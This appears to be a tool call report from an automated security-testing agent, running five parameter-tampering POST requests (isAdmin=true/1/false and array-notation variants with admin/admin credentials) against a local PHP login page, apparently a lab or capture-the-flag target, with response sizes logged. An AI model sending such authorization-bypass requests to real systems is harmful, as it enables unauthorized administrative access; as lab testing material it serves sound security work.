# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2
- **Identifier**: isadmin_param_tamper_5variants
- **Call ID**: 3IwtwGKYW3ILtEWfNUuxnTEHDzE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 200
method: POST
packet: |-
    POST /index.php HTTP/1.1
    Host: 127.0.0.1:32827
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    {{PATH}}
paths: |-
    username=admin&password=admin&isAdmin=true
    username=admin&password=admin&isAdmin=1
    username=admin&password=admin&isAdmin=True
    username=admin&password=admin&isAdmin=false
    username%5b%5d=admin&password%5b%5d=admin&isAdmin%5b%5d=true
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/5] username=admin&password=admin&isAdmin=1 -> Status: 200, Size: 3223 bytes
[info] [1/5] username=admin&password=admin&isAdmin=true -> Status: 200, Size: 3311 bytes
[info] [3/5] username=admin&password=admin&isAdmin=True -> Status: 200, Size: 3223 bytes
[info] [4/5] username=admin&password=admin&isAdmin=false -> Status: 200, Size: 3223 bytes
[info] [5/5] username%5b%5d=admin&password%5b%5d=admin&isAdmin%5b%5d=true -> Status: 200, Size: 3223 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2366370633.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #2 ---
Path: username=admin&password=admin&isAdmin=1
Status: 200
Size: 3223 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:41:36 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3223

<
... (truncated)

--- Request #1 ---
Path: username=admin&password=admin&isAdmin=true
Status: 200
Size: 3311 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:41:36 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3311

<
... (truncated)

--- Request #3 ---
Path: username=admin&password=admin&isAdmin=True
Status: 200
Size: 3223 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:41:36 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3223

<
... (truncated)

--- Request #4 ---
Path: username=admin&password=admin&isAdmin=false
Status: 200
Size: 3223 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:41:36 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3223

<
... (truncated)

--- Request #5 ---
Path: username%5b%5d=admin&password%5b%5d=admin&isAdmin%5b%5d=true
Status: 200
Size: 3223 bytes
HTTPS: false
Response (truncated to 200 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:41:36 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3223

<
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      username=admin&password=admin&isAdmin=1            200      3223      
[info] 1      username=admin&password=admin&isAdmin=true         200      3311      
[info] 3      username=admin&password=admin&isAdmin=True         200      3223      
[info] 4      username=admin&password=admin&isAdmin=false        200      3223      
[info] 5      username%5b%5d=admin&password%5b%5d=admin&isA...   200      3223      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
